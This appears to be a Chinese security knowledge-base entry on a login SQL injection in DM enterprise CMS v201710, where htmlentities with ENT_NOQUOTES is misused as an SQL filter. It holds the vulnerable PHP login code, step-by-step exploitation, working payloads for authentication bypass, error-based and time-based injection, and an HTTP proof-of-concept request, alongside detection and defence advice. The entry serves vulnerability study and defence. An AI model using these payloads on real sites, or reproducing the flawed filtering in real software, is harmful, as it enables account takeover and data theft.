---
id: web-generic-sqli-dm-cms-login-htmlentities-ent-noquotes
title: DM 企业建站登录处用 htmlentities(..., ENT_NOQUOTES) “过滤”：单双引号都不转义，email/password 直接拼进 SELECT 造成登录 SQL 注入
type: scenario
domain: web
path: web/generic/sqli
technique: dm-cms-login-htmlentities-ent-noquotes-sqli
tags:
- php
- cms
- sqli
- htmlentities
- ent-noquotes
- login
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-13'
updated: '2026-12-13'
affected_versions: DM企业建站系统 v201710
verification:
  verified_by: V1185
  verified_at: '2026-12-13T19:55:43+08:00'
  notes: 已对照原文与图片核对 ENT_NOQUOTES 与登录 SELECT 拼接；未实测登录注入
url: /docs/web/generic/sqli/web-generic-sqli-dm-cms-login-htmlentities-ent-noquotes/
draft: false
kb_aliases:
- ENT_NOQUOTES 注入
- htmlentities 不转义引号
- DM 建站登录注入
- htmlentitiesdm
- 邮箱参数 SQL 注入
---

## 一句话结论

DM 企业建站系统 v201710 的登录处理把 `user`/`password` 先经过自定义函数 `htmlentitiesdm()`——内部是 `htmlentities(trim($v), ENT_NOQUOTES, 'utf-8')`，该 flags 单双引号都不转义——随后直接把 `$user` 拼进 `select * from <user_table> where email='$user' and ps='$pscrypt' ...`。攻击者在 email 中提交单引号即可闭合字符串注入 SQL，绕过登录或读取数据库。

## 原理

- `htmlentities($str, ENT_NOQUOTES)` 只转换 `& < >` 等字符，**不转换单引号和双引号**（`ENT_COMPAT` 才转双引号，`ENT_QUOTES` 两者都转）。用它做 SQL 过滤属于用错工具：SQL 注入的关键字符正是引号。
- 登录代码形态（`admindm-yourname/mod_common/login.php`）：
  `$user = @htmlentitiesdm(trim($_POST['user'])); $ps = @htmlentitiesdm(trim($_POST['password']));`
  `$ss_P = "select * from ".TABLE_USER." where email='$user' and ps='$pscrypt' order by id desc limit 1";`
  只有长度大于等于 2 的校验，没有任何 SQL 转义/参数化。
- `$pscrypt` 是 `crypt($ps, $salt)` 的结果，通常不可注入；但 `email` 字段完全可控，闭合单引号后可追加 `or 1=1#`、`union select`、报错/时间盲注。
- 由于 `htmlentities` 会把 `&` 转成 `&amp;` 等，构造 payload 时避免使用这些字符即可；单引号、空格、`#`、`or` 均原样保留。

## 触发条件

- DM 企业建站系统 v201710（原文版本），登录入口可访问。
- 代码使用 `htmlentities(..., ENT_NOQUOTES)`（或不含 ENT_QUOTES 的 flags）作为 SQL 过滤。
- email 参数拼进带引号的 SQL 字符串字面量。

## 利用步骤

1. 抓取后台/会员登录请求，确认 `user`(email) 进入 `htmlentitiesdm` 后拼接 SELECT。
2. 提交 `user=' or 1=1#`（长度≥2）尝试恒真登录；如需绕过密码校验，可让查询返回第一条用户。
3. 进一步用 `' and updatexml(1,concat(0x7e,(select ...)),1)#` 报错读取，或 `' and sleep(3)#` 时间盲注。
4. 结合数据库内容伪造登录/接管账号。

## PoC

```http
POST /admindm-yourname/mod_common/login.php HTTP/1.1
Content-Type: application/x-www-form-urlencoded

act=Login&user='%20or%201=1%23&password=x
```

生成的 SQL 片段：

```sql
select * from dm_user where email='' or 1=1#' and ps='...' order by id desc limit 1
```

## 变体与关联

- 变体：`htmlspecialchars(..., ENT_NOQUOTES)`、`htmlentities($s, ENT_COMPAT)`（只转双引号）在单引号 SQL 中同样不安全；`addslashes` 后接 htmlentities 等「错层过滤」也可能失效。
- 关联：SQL 注入过滤错用 HTML 编码函数的同类问题；`htmlspecialchars` 单引号属性 XSS 是同一 flags 问题在输出侧的体现。
- 防御：SQL 用预处理参数绑定；HTML 编码只用于 HTML 输出上下文；登录参数做类型/格式白名单（邮箱正则）。

## 检测与防御

- 检测：登录 email 参数含单引号、`or`、`#`、`sleep`、`updatexml`；SQL 日志出现异常 SELECT；源码搜索 `htmlentities` 与 SQL 拼接同处。
- 防御：参数化查询；错误信息不回显；`ENT_QUOTES` + 上下文正确的输出编码；登录失败信息统一。
